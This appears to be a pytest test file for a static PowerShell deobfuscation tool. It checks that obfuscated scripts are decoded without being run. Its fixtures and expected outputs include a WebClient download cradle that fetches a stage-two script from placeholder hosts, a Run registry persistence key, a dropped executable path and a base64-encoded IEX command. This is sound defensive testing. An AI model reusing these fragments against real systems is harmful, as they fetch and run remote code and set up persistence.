"""Static PowerShell cleanup behavior and non-execution guarantees."""

from __future__ import annotations

import ast
from pathlib import Path

from decodedesk.core import analyze, analyze_text
from decodedesk.powershell import deobfuscate, detect_indicators, looks_like_powershell

FIXTURES = Path(__file__).resolve().parent / "fixtures"
PACKAGE = Path(__file__).resolve().parents[1] / "src" / "decodedesk"


def _nodes(root):
    yield root
    for child in root.children:
        yield from _nodes(child)


def test_backtick_fixture_pipeline() -> None:
    analysis = analyze((FIXTURES / "ps_backtick_iex.txt").read_bytes(), depth=5)
    power = [node for node in _nodes(analysis.root) if node.powershell][0]
    meta = power.powershell
    assert meta is not None
    assert meta["cleaned_script"].strip() == (
        "(New-Object Net.WebClient).DownloadString("
        "'http://backtick.example.org/stage2.ps1')"
    )
    actions = [step["action"] for step in meta["transforms"]]
    assert actions == [
        "decode_frombase64",
        "remove_backticks",
        "resolve_call_operator",
        "unwrap_iex",
    ]


def test_char_join_fixture_reconstructs_strings() -> None:
    analysis = analyze((FIXTURES / "ps_char_join.txt").read_bytes(), depth=5)
    power = [node for node in _nodes(analysis.root) if node.powershell][0]
    meta = power.powershell
    assert meta is not None
    cleaned = meta["cleaned_script"]
    assert "$url = 'http://char.example.net/stage2.ps1'" in cleaned
    assert "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" in cleaned
    assert "SoftwQQare" not in cleaned
    assert "$drop = 'C:\\Users\\Public\\updater.exe'" in cleaned
    actions = [step["action"] for step in meta["transforms"]]
    for action in (
        "resolve_char_codes",
        "resolve_char_arrays",
        "resolve_join",
        "resolve_replace",
        "resolve_call_operator",
        "unwrap_iex",
    ):
        assert action in actions


def test_url_encoded_launcher_does_not_create_garbage_branch() -> None:
    analysis = analyze((FIXTURES / "chain_url_ps.txt").read_bytes(), depth=5)
    power_nodes = [node for node in _nodes(analysis.root) if node.powershell]
    assert len(power_nodes) == 1
    assert power_nodes[0].id == "0.1.1"
    assert power_nodes[0].depth == 2


def test_encoded_command_is_decoded_without_running() -> None:
    text = (
        "powershell.exe -NoProfile -EncodedCommand "
        "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
    )
    result = deobfuscate(text)
    assert result["transformed"] is True
    assert "New-Object" in result["cleaned_script"]
    assert any(step["action"] == "decode_encoded_command" for step in result["transforms"])


def test_benign_powershell_mentions_are_not_cleaned() -> None:
    text = "IEX is a stock ticker symbol. Invoke-Expression is a PowerShell cmdlet."
    analysis = analyze_text(text, depth=5)
    assert analysis.root.children == []
    assert analysis.entropy_summary["powershell_cleaned"] is False


def test_launcher_only_text_does_not_trigger_powershell_pass() -> None:
    text = "powershell.exe%20-NoProfile%20-WindowStyle%20Hidden"
    assert looks_like_powershell(text) is False or "IEX" not in detect_indicators(text)
    analysis = analyze_text(text, depth=5)
    assert all(not node.powershell for node in _nodes(analysis.root))


def test_detects_backtick_noise() -> None:
    assert "Backtick insertion" in detect_indicators('& ("I`E`X") (Get-Process)')


def test_package_has_no_dynamic_execution_primitives() -> None:
    forbidden_imports = {"subprocess", "ctypes", "multiprocessing"}
    forbidden_calls = {"eval", "exec", "compile", "__import__"}
    for path in PACKAGE.glob("*.py"):
        tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    assert alias.name.split(".")[0] not in forbidden_imports
            elif isinstance(node, ast.ImportFrom):
                assert (node.module or "").split(".")[0] not in forbidden_imports
            elif isinstance(node, ast.Call) and isinstance(node.func, ast.Name):
                assert node.func.id not in forbidden_calls


def test_format_and_replace_helpers() -> None:
    formatted = deobfuscate("Write-Output ('{0}{1}' -f 'Po','werShell')")
    assert formatted["transformed"] is True
    assert "PowerShell" in formatted["cleaned_script"]
    assert any(step["action"] == "resolve_format" for step in formatted["transforms"])

    replaced = deobfuscate("Write-Output ('hXXp://example.org/a' -replace 'XX','tt')")
    assert replaced["transformed"] is True
    assert "http://example.org/a" in replaced["cleaned_script"]
    assert any(step["action"] == "resolve_replace" for step in replaced["transforms"])
